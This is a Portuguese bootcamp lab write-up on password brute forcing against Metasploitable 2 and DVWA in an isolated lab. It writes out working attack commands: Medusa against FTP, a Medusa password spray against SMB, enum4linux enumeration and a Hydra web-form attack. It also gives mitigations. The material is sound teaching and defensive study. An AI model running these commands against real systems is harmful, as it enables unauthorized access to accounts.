# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Projeto prático do **Bootcamp Santander — Cibersegurança (DIO)**. O objetivo é simular
ataques de força bruta em um ambiente controlado e isolado, documentando os comandos
utilizados, a validação dos acessos obtidos e as medidas de mitigação.

> ⚠️ **Aviso legal:** todos os testes foram realizados em um laboratório próprio,
> isolado em rede *host-only*, contra a máquina **Metasploitable 2** (intencionalmente
> vulnerável). Técnicas de força bruta só devem ser usadas em sistemas próprios ou com
> autorização explícita.

---

## 🧰 Ambiente

| Componente   | Detalhe                                   |
|--------------|-------------------------------------------|
| Atacante     | Kali Linux (VirtualBox)                   |
| Alvo         | Metasploitable 2 — `192.168.56.102`       |
| Rede         | Host-only, isolada da internet            |
| Ferramentas  | nmap, Medusa, Hydra, enum4linux, FTP      |

As duas VMs foram configuradas em uma **rede host-only** do VirtualBox, garantindo que o
ambiente vulnerável ficasse isolado da internet e da rede local.

---

## 1. Reconhecimento

Varredura de portas e identificação dos serviços e versões no alvo:

```bash
nmap -sV -p 21,139,445,80 192.168.56.102
```

Serviços relevantes identificados:

- **21/tcp** — FTP (vsftpd 2.3.4)
- **80/tcp** — HTTP (Apache 2.2.8, hospeda o DVWA)
- **139,445/tcp** — SMB (Samba 3.x)

![Reconhecimento com nmap](images/nmap.png)

---

## 2. Wordlists

Foram criadas duas wordlists simples, com usuários e senhas comuns/padrão:

```bash
echo -e 'user\nmsfadmin\nadmin\nroot' > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

Os arquivos estão disponíveis na pasta [`wordlists/`](wordlists/).

---

## 3. Força bruta em FTP (Medusa)

Teste de todas as combinações de usuário e senha contra o serviço FTP:

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
```

**Resultado:** credencial encontrada — `msfadmin:msfadmin`.

![Medusa no FTP](images/ftp-medusa.png)

### Validação do acesso

Login manual no FTP com a credencial descoberta, confirmando o acesso:

```bash
ftp 192.168.56.102
```

```
230 Login successful.
```

![Login FTP validado](images/ftp-login.png)

---

## 4. SMB — Enumeração de usuários e Password Spraying

### 4.1. Enumeração de usuários

Antes do ataque, os usuários do SMB foram enumerados com o enum4linux:

```bash
enum4linux -U 192.168.56.102
```

![Enumeração SMB](images/smb-enum.png)

![Usuários enumerados](images/smb-enum-users.png)

### 4.2. Password Spraying

Diferente da força bruta (muitas senhas em um usuário), o **password spraying** testa
uma única senha contra vários usuários — reduzindo o risco de bloqueio de contas:

```bash
medusa -h 192.168.56.102 -U users.txt -p msfadmin -M smbnt
```

**Resultado:** credencial encontrada — `msfadmin:msfadmin` com acesso ao compartilhamento
`ADMIN$` (`SUCCESS (ADMIN$ - Access Allowed)`).

![Password spraying SMB](images/smb-medusa.png)

---

## 5. Formulário web (DVWA)

Também foi explorado o cenário de ataque a formulário web, usando a página *Brute Force*
do **DVWA** (com segurança em nível *Low*). O ataque foi realizado com o **Hydra**, pois
o módulo `web-form` do Medusa tem suporte limitado a sessões baseadas em cookie.

Comando utilizado:

```bash
hydra 192.168.56.102 -l admin -P pass.txt http-get-form \
"/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: PHPSESSID=<sessao>; security=low"
```

### Aprendizado

O cenário web exigiu passar os **cookies de sessão** (`PHPSESSID` e `security`) dentro do
comando, já que o DVWA só responde ao ataque com uma sessão autenticada. Na prática, a
sintaxe do Hydra para injetar o cabeçalho `Cookie` é sensível: os dois-pontos internos do
cabeçalho entram em conflito com o separador de campos (`:`) do módulo `http-get-form`.
Esse foi um aprendizado importante sobre a diferença entre atacar serviços de rede
(FTP/SMB), onde a autenticação é direta, e aplicações web, onde é preciso lidar com
estado de sessão (cookies/tokens).

![Ataque ao DVWA](images/dvwa-tentativa.png)

---

## 6. Medidas de mitigação

- **Senhas fortes e únicas**, eliminando credenciais padrão como `msfadmin:msfadmin`.
- **Bloqueio de conta** após N tentativas falhas (ex.: `fail2ban`, `pam_tally2`).
- **Rate limiting** e atraso progressivo entre tentativas de login.
- **Autenticação multifator (MFA)** nos serviços que suportam.
- **Desativar serviços desnecessários** e em texto puro (FTP/Telnet), preferindo
  alternativas cifradas (SFTP/SSH).
- **Monitoramento e alertas** de logins falhos nos logs (`/var/log/auth.log`).
- **CAPTCHA e tokens anti-CSRF** em formulários web.
- Manter os softwares **atualizados** — o `vsftpd 2.3.4` e o Samba antigo do
  Metasploitable possuem vulnerabilidades conhecidas.

---

## ✅ Conclusão

O laboratório demonstrou, na prática, como senhas fracas ou padrão tornam serviços
triviais de comprometer por força bruta. Foram obtidos acessos reais nos serviços **FTP**
e **SMB** da máquina alvo, e reforçada a distinção entre **força bruta** (muitas senhas em
um usuário) e **password spraying** (uma senha em vários usuários). O cenário web (DVWA)
evidenciou o desafio adicional de lidar com sessões autenticadas. As medidas de mitigação
listadas reduzem drasticamente a superfície de ataque.
